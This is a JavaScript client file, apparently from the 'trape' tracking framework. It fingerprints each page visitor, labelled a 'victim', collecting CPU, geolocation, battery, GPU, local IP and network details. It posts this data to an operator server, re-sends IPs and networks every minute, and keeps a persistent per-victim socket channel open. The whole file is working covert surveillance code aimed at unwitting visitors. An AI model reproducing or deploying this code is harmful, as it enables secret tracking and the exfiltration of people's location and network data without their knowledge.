$(document).ready(function($) {

    function registerVictim(geoData) {
        var d = getVictimData();

        if (geoData) {
            $.extend(true, d, geoData);
        }

        var parser = new UAParser();

        d.cpu = JSON.stringify(parser.getCPU())
            .replace(/"/gi, '')
            .replace(/{/gi, '')
            .replace(/}/gi, '')
            .replace(/:/gi, ' : ') + ' - ' + (navigator.hardwareConcurrency ? navigator.hardwareConcurrency + ' Cores' : '');

        d.refer = document.location.host;

        $.ajax({
            url: window.serverPath + "/register",
            data: d,
            dataType: "json",
            type: "POST",
            success: function(response) {
                if (response.status == 'OK'){
                    window._trapeVId = response.vId;
                    try { localStorage.setItem("trape_vId", response.vId); } catch(e) {}
                    conChange();
                    queryGPU();
                    locateV();
                    tping();
                    detectBattery();
                    navigation_mode();

                    objUser.getIPs();
                    objUser.sendNetworks();

                    setInterval(function(){
                        objUser.getIPs();
                        objUser.sendNetworks();
                    }, 60000);

                    createSockets();
                }
            },
            error: function(error) {}
        });
    }

    $.ajax({
        url: 'https://api.ipgeolocation.io/ipgeo?apiKey=' + window.IpInfoApiKey,
        dataType: "json",
        type: "GET",
        success: function(data) {
            registerVictim(data);
        },
        error: function(error) {
            registerVictim(null);
        }
    });
});

function createSockets(){
    if (typeof(io) != 'undefined') {
        namespace = '/trape';
        if (window.serverPath == ''){
            var _port = location.port;
        var _host = document.domain + (_port ? ':' + _port : '');
        socketTrape = io.connect(location.protocol + '//' + _host + namespace);
        } else{
            socketTrape = io.connect(window.serverPath + namespace);
        }
    }

    if (socketTrape != null){
        window.onbeforeunload = function(e) {
            var d = getVictimData();
            socketTrape.emit('disconnect_request', d);
            return true;
        }
    }

    if (socketTrape != undefined) {
        socketTrape.on('connect', function() {
            var vId = (window._trapeVId) || (function(){ try { return localStorage.trape_vId; } catch(e) { return null; } })();
            socketTrape.emit('join', {room: vId});
        });
        defineSockets(socketTrape);
    }
}